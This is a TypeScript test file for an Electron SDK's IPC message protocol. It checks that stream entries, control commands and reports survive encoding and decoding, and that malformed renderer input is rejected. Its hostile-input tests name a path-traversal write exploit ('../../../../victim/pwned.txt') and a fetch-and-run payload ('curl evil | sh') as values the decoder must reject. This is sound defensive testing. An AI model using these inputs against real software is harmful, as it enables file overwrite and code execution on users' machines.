import type { StreamingCaptureEntry } from '@bugsee/core';
import { DEFAULT_FILENAMES } from '@bugsee/protocol';
import { describe, expect, it } from 'vitest';
import {
  type ControlMessage,
  decodeControl,
  decodeReport,
  decodeStreamEntry,
  encodeControl,
  encodeHello,
  encodeReport,
  encodeStreamEntry,
  isHello,
  isReport,
} from './protocol';

const streamEntry = (over: Partial<StreamingCaptureEntry> = {}): StreamingCaptureEntry => ({
  type: 'network' as StreamingCaptureEntry['type'],
  seq: 7,
  timestamp: 1000,
  mono: 12.5,
  timeOrigin: 999,
  redacted: false,
  payload: '{"url":"x"}',
  ...over,
});

describe('encodeStreamEntry', () => {
  it('produces a valid JSON envelope with the payload spliced in verbatim (not double-escaped)', () => {
    const raw = encodeStreamEntry(streamEntry());
    const parsed = JSON.parse(raw);
    expect(parsed.k).toBe('entry');
    expect(parsed.t).toBe('network');
    expect(parsed.s).toBe(7);
    expect(parsed.ts).toBe(1000);
    expect(parsed.mono).toBe(12.5);
    expect(parsed.o).toBe(999);
    expect(parsed.red).toBe(false);
    expect(parsed.p).toEqual({ url: 'x' }); // spliced as a JSON object, not a string
  });
});

describe('decodeStreamEntry', () => {
  it('round-trips an encoded entry (payload re-serialized for StoredEntry.serialized)', () => {
    const decoded = decodeStreamEntry(encodeStreamEntry(streamEntry({ redacted: true })));
    expect(decoded).toEqual({
      type: 'network',
      seq: 7,
      timestamp: 1000,
      mono: 12.5,
      timeOrigin: 999,
      redacted: true,
      payload: '{"url":"x"}',
    });
  });

  it('round-trips the anchor flag, putting nothing extra on the wire for an ordinary entry', () => {
    const anchored = encodeStreamEntry(streamEntry({ anchor: true }));
    expect(decodeStreamEntry(anchored)?.anchor).toBe(true);
    const plain = encodeStreamEntry(streamEntry());
    expect(JSON.parse(plain)).not.toHaveProperty('a');
    expect(decodeStreamEntry(plain)).not.toHaveProperty('anchor');
  });

  it('honours only the exact wire flag `a: 1` from the (untrusted) renderer', () => {
    for (const a of ['yes', true, 'true', null, {}, false, 2]) {
      const raw = JSON.stringify({ k: 'entry', t: 'replay', s: 1, ts: 1, p: {}, a });
      expect(decodeStreamEntry(raw)).not.toHaveProperty('anchor');
    }
    const raw = JSON.stringify({ k: 'entry', t: 'replay', s: 1, ts: 1, p: {}, a: 1 });
    expect(decodeStreamEntry(raw)?.anchor).toBe(true);
  });

  it('returns undefined for invalid JSON', () => {
    expect(decodeStreamEntry('<<not json>>')).toBeUndefined();
  });

  it('returns undefined for a non-entry message or one missing the type', () => {
    expect(decodeStreamEntry(JSON.stringify({ k: 'control' }))).toBeUndefined();
    expect(decodeStreamEntry(JSON.stringify({ k: 'entry' }))).toBeUndefined();
    // a non-entry kind is rejected even when it carries a `t` (the kind, not just the type, must match)
    expect(decodeStreamEntry(JSON.stringify({ k: 'control', t: 'log', p: {} }))).toBeUndefined();
  });

  it('defaults absent numeric/flag fields', () => {
    const decoded = decodeStreamEntry(JSON.stringify({ k: 'entry', t: 'log', p: { m: 1 } }));
    expect(decoded).toMatchObject({
      type: 'log',
      seq: 0,
      timestamp: 0,
      mono: 0,
      timeOrigin: 0,
      redacted: false,
    });
  });

  it('returns undefined for a control message (not a stream entry)', () => {
    expect(decodeStreamEntry(encodeControl({ command: 'pause' }))).toBeUndefined();
  });
});

describe('encodeControl / decodeControl', () => {
  it('round-trips each control command (main→renderer)', () => {
    for (const command of ['pause', 'resume', 'flush', 'stop'] as const) {
      expect(decodeControl(encodeControl({ command }))).toEqual({ command });
    }
  });

  it('round-trips the checkout command (main asks every renderer for a fresh replay base)', () => {
    expect(decodeControl(encodeControl({ command: 'checkout' }))).toEqual({ command: 'checkout' });
  });

  it('round-trips the session handshake reply (carries the assigned session id)', () => {
    const msg: ControlMessage = { command: 'session', sessionId: 'sess-42' };
    expect(decodeControl(encodeControl(msg))).toEqual(msg);
  });

  it('round-trips the blackout commands (main→renderer blackout forwarding)', () => {
    expect(decodeControl(encodeControl({ command: 'blackout-start' }))).toEqual({
      command: 'blackout-start',
    });
    expect(decodeControl(encodeControl({ command: 'blackout-end' }))).toEqual({
      command: 'blackout-end',
    });
  });

  it('the session reply can carry the main blackout state (true AND false survive the wire)', () => {
    for (const blackout of [true, false]) {
      const msg: ControlMessage = { command: 'session', sessionId: 's', blackout };
      expect(decodeControl(encodeControl(msg))).toEqual(msg);
    }
    // Omitted when not provided.
    expect(JSON.parse(encodeControl({ command: 'session', sessionId: 's' }))).not.toHaveProperty(
      'bo',
    );
  });

  it('ignores a non-boolean blackout flag on the wire (untrusted-shaped input)', () => {
    const raw = JSON.stringify({ k: 'control', c: 'session', sid: 's', bo: 'yes' });
    expect(decodeControl(raw)).toEqual({ command: 'session', sessionId: 's' });
  });

  it('the session reply can carry the trace names the host owns (`ho`); omitted when not provided', () => {
    const msg: ControlMessage = {
      command: 'session',
      sessionId: 's',
      hostOwnedTraces: ['displays', 'ram_js_heap_total'],
    };
    expect(JSON.parse(encodeControl(msg))).toMatchObject({ ho: ['displays', 'ram_js_heap_total'] });
    expect(decodeControl(encodeControl(msg))).toEqual(msg);
    expect(JSON.parse(encodeControl({ command: 'session', sessionId: 's' }))).not.toHaveProperty(
      'ho',
    );
    // an EMPTY declaration is meaningful (the host owns nothing) and survives
    const none: ControlMessage = { command: 'session', sessionId: 's', hostOwnedTraces: [] };
    expect(decodeControl(encodeControl(none))).toEqual(none);
  });

  it.each([
    ['a string', 'displays'],
    ['an object', { displays: true }],
    ['a non-string element', ['displays', 3]],
    ['an empty name', ['']],
    ['an over-long name', ['x'.repeat(65)]],
    ['too many names', Array.from({ length: 65 }, (_, i) => `t${i}`)],
  ])('ignores a malformed `ho` (%s) on the wire without losing the rest of the message', (_n, ho) => {
    const raw = JSON.stringify({ k: 'control', c: 'session', sid: 's', ho });
    expect(decodeControl(raw)).toEqual({ command: 'session', sessionId: 's' });
  });

  // Round 22: valid JSON that is not an object (`null` above all) threw a TypeError out of the renderer's control listener.
  it.each([
    'null',
    '5',
    '"control"',
    'true',
  ])('a non-object JSON control (%s) is not a control, never a throw', (raw) => {
    expect(() => decodeControl(raw)).not.toThrow();
    expect(decodeControl(raw)).toBeUndefined();
  });

  it('ignores a non-string `sid` on the wire (untrusted-shaped input)', () => {
    for (const sid of [5, null, true, {}, ['s']]) {
      const raw = JSON.stringify({ k: 'control', c: 'session', sid });
      expect(decodeControl(raw)).toEqual({ command: 'session' });
    }
  });

  it('round-trips the key-window flag (`kw`): true AND false survive, on the session reply and on the window-key command', () => {
    for (const keyWindow of [true, false]) {
      const reply: ControlMessage = { command: 'session', sessionId: 's', keyWindow };
      expect(decodeControl(encodeControl(reply))).toEqual(reply);
      const change: ControlMessage = { command: 'window-key', keyWindow };
      expect(decodeControl(encodeControl(change))).toEqual(change);
    }
    expect(JSON.parse(encodeControl({ command: 'session', sessionId: 's' }))).not.toHaveProperty(
      'kw',
    );
  });

  it('ignores a non-boolean `kw` on the wire', () => {
    const raw = JSON.stringify({ k: 'control', c: 'session', sid: 's', kw: 'yes' });
    expect(decodeControl(raw)).toEqual({ command: 'session', sessionId: 's' });
  });

  it('omits sessionId when absent (not encoded as undefined)', () => {
    const raw = encodeControl({ command: 'pause' });
    expect(JSON.parse(raw)).not.toHaveProperty('sid');
    expect(decodeControl(raw)).toEqual({ command: 'pause' });
  });

  it('returns undefined for invalid JSON', () => {
    expect(decodeControl('<<nope>>')).toBeUndefined();
  });

  it('returns undefined for a non-control kind', () => {
    expect(decodeControl(JSON.stringify({ k: 'entry', c: 'pause' }))).toBeUndefined();
  });

  it('returns undefined for an unknown / missing command', () => {
    expect(decodeControl(JSON.stringify({ k: 'control', c: 'explode' }))).toBeUndefined();
    expect(decodeControl(JSON.stringify({ k: 'control' }))).toBeUndefined();
  });
});

describe('encodeHello / isHello', () => {
  it('encodes a hello handshake request and recognizes it', () => {
    const raw = encodeHello();
    expect(isHello(raw)).toBe(true);
  });

  it('does not recognize non-hello messages or invalid JSON', () => {
    expect(isHello(encodeControl({ command: 'pause' }))).toBe(false);
    expect(isHello(encodeStreamEntry(streamEntry()))).toBe(false);
    expect(isHello('<<nope>>')).toBe(false);
  });
});

// The renderer is UNTRUSTED input.
//
// `decodeStreamEntry` parses JSON that arrives over IPC from a renderer, and the preload deliberately
// exposes `post()` to the page's main world. XSS in loaded content — or a compromised renderer-side npm
// dependency — is the standard Electron threat model, so every field here is attacker-controlled.
//
// The review proved that `t` was passed through verbatim into
// `store.add({ type })`, reaching `join(chunkDir(...), file)` in the disk-backed chunk store (the DEFAULT
// on Electron main). A `t` of `../../../../victim/pwned.txt` wrote OUTSIDE the capture root, with
// attacker-controlled content, append-only — i.e. appending to `~/.zshrc` or any `.js` the app loads is
// code execution as the user, delivered by the SDK.
describe('decodeStreamEntry — hostile renderer input', () => {
  const entry = (over: Record<string, unknown>): string =>
    JSON.stringify({ k: 'entry', t: 'log', p: { a: 1 }, ...over });

  it('rejects a path-traversal file type (the proven arbitrary-write exploit)', () => {
    expect(decodeStreamEntry(entry({ t: '../../../../victim/pwned.txt' }))).toBeUndefined();
  });

  it('rejects any type outside the known FileType set', () => {
    for (const t of ['', 'logs', 'LOG', 'log/../x', 'a\u0000b', '/abs/path', 'C:\\win', '..']) {
      expect(decodeStreamEntry(entry({ t }))).toBeUndefined();
    }
  });

  it('rejects a non-string type (arrays and objects also reach path.join)', () => {
    for (const t of [1, true, null, ['log'], { toString: () => 'log' }]) {
      expect(decodeStreamEntry(entry({ t }))).toBeUndefined();
    }
  });

  it('accepts every legitimate FileType', () => {
    for (const t of [...Object.keys(DEFAULT_FILENAMES), 'attachment']) {
      expect(decodeStreamEntry(entry({ t }))?.type).toBe(t);
    }
  });

  it('rejects a non-numeric timestamp, which lands verbatim in the written frame', () => {
    // The disk frame is `${timestamp}\t${serialized}\n`, so a string `ts` with newlines injects records —
    // and was how the proven exploit smuggled a shell script into the written file.
    for (const ts of [
      '#!/bin/sh\ncurl evil | sh',
      {},
      [],
      true,
      Number.NaN,
      Number.POSITIVE_INFINITY,
    ]) {
      expect(decodeStreamEntry(entry({ ts }))).toBeUndefined();
    }
  });

  it('still accepts a well-formed entry, and defaults an absent timestamp', () => {
    expect(decodeStreamEntry(entry({ ts: 1700000000000 }))?.timestamp).toBe(1700000000000);
    expect(decodeStreamEntry(entry({}))?.timestamp).toBe(0);
  });

  it('rejects non-numeric seq / mono / timeOrigin rather than coercing them', () => {
    for (const field of ['s', 'mono', 'o']) {
      expect(decodeStreamEntry(entry({ [field]: 'x' }))).toBeUndefined();
    }
  });
});

describe('decodeStreamEntry — the payload field', () => {
  it('rejects a message with NO payload rather than emitting a non-string one', () => {
    // JSON.stringify(undefined) returns undefined, NOT a string — so an omitted `p` silently broke the
    // decoder's own `payload: string` contract and reached store.add({ serialized: undefined }), throwing
    // out of the ipcMain listener on the memory store.
    expect(decodeStreamEntry('{"k":"entry","t":"log"}')).toBeUndefined();
    expect(decodeStreamEntry('{"k":"entry","t":"log","p":null}')?.payload).toBe('null');
  });

  it('always yields a string payload for every accepted message', () => {
    for (const p of ['{}', '[]', '1', '"s"', 'true', 'null', '{"a":{"b":[1,2]}}']) {
      const decoded = decodeStreamEntry(`{"k":"entry","t":"log","p":${p}}`);
      expect(typeof decoded?.payload).toBe('string');
    }
  });
});

describe('decodeReport — hostile / malformed input', () => {
  it('rejects non-JSON', () => {
    expect(decodeReport('not json')).toBeUndefined();
  });

  it('rejects a non-report kind and a non-object payload', () => {
    expect(decodeReport(JSON.stringify({ k: 'entry', p: {} }))).toBeUndefined();
    for (const p of ['str', 1, true, null, ['a']]) {
      expect(decodeReport(JSON.stringify({ k: 'report', p }))).toBeUndefined();
    }
  });

  it('rejects when either half of the payload is not a plain object', () => {
    const cases = [
      { source: 'x', report: {} },
      { source: {}, report: 'x' },
      { source: [], report: {} },
      { source: {}, report: [] },
      { report: {} }, // source missing
      { source: {} }, // report missing
    ];
    for (const p of cases) {
      expect(decodeReport(JSON.stringify({ k: 'report', p }))).toBeUndefined();
    }
  });

  it('rejects a non-finite / non-numeric timestamp, and defaults an absent one', () => {
    const p = { source: {}, report: {} };
    for (const ts of ['1', {}, [], true, null]) {
      expect(decodeReport(JSON.stringify({ k: 'report', p, ts }))).toBeUndefined();
    }
    expect(decodeReport(JSON.stringify({ k: 'report', p }))?.timestamp).toBe(0);
  });

  it('round-trips a well-formed report through encodeReport', () => {
    const raw = encodeReport({ type: 'crash', mechanism: 'uncaught' }, { summary: 's' }, 5);
    expect(decodeReport(raw)).toEqual({
      source: { type: 'crash', mechanism: 'uncaught' },
      report: { summary: 's' },
      timestamp: 5,
    });
    expect(isReport(raw)).toBe(true);
    expect(isReport('nope')).toBe(false);
    expect(isReport(JSON.stringify({ k: 'entry' }))).toBe(false);
  });

  it('carries the flood-control note count the renderer already counted noted (only a positive whole number)', () => {
    const raw = encodeReport({ type: 'crash', mechanism: 'uncaught' }, { summary: 's' }, 5, 4);
    expect(decodeReport(raw)?.floodNoted).toBe(4);
    // None to carry: the field is not sent at all.
    expect(JSON.parse(encodeReport({}, {}, 5, 0)) as object).not.toHaveProperty('fn');
    for (const fn of [-1, 0, 1.5, '3', null, Number.MAX_SAFE_INTEGER + 2]) {
      const decoded = decodeReport(
        JSON.stringify({ k: 'report', p: { source: {}, report: {} }, fn }),
      );
      expect(decoded, String(fn)).toBeDefined(); // a bad count never costs the incident
      expect(decoded?.floodNoted, String(fn)).toBeUndefined();
    }
  });
});
